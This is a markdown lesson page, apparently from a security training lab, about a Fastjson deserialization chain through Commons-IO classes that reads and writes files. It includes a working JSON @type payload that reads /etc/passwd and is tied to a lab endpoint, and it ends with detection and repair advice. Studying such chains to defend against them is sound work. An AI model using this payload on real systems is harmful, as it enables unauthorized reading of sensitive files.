---
id: commons-io-rw
title: Commons-IO read and write file chain
category: File Read/Write
navLabel: Read file (error report)
navOrder: 16
learnOrder: 30
difficulty: Intermediate
affected: "<=1.2.68"
dependencies: commons-io
scenario: commons-io-rw
businessEndpoint: /app/api/profile/save
businessField: prefs
summary: Use BOMInputStream/ReaderInputStream/URLReader to read files, or WriterOutputStream/FileWriterWithEncoding to write files.
versions: <=1.2.68
---

# Commons-IO read and write file chain

## Overview
Use BOMInputStream/ReaderInputStream/URLReader to read files, or WriterOutputStream/FileWriterWithEncoding to write files.

> Applicable version: <=1.2.68 Dependency: commons-io

## Principle
- URLReader reads file:/// or http:// resources
- BOMInputStream error echo to achieve blind reading
- WriterOutputStream + FileWriterWithEncoding writes files

## Call chain
Click "🔗View call chain" on the upper right to expand it layer by layer: entry → parsing/verification → gadget → sink.

## Trigger conditions
- Commons-io exists (2.0~2.6 or 2.7~2.8)
- Controllable @type chain

## Reproduction steps
1. Read files: construct BOMInputStream + URLReader
2. Write files: WriterOutputStream + FileWriterWithEncoding
3. Verify file content/marker

## Payload
```json
{"x":{"@type":"org.apache.commons.io.input.BOMInputStream","delegate":{"@type":"org.apache.commons.io.input.ReaderInputStream","reader":{"@type":"jdk.nashorn.api.scripting.URLReader","url":"file:///etc/passwd"}}}}
```

## Detection and Repair
- Upgrade commons-io/Fastjson
- Detect URLReader/BOMInputStream characteristics
- Limit file protocol

## Business scenario binding
- Business endpoint: `/app/api/profile/save`
- Injection field: `prefs`
- Edit this field in "Business Scenario → Personal Center/Order Query" on the right to reproduce.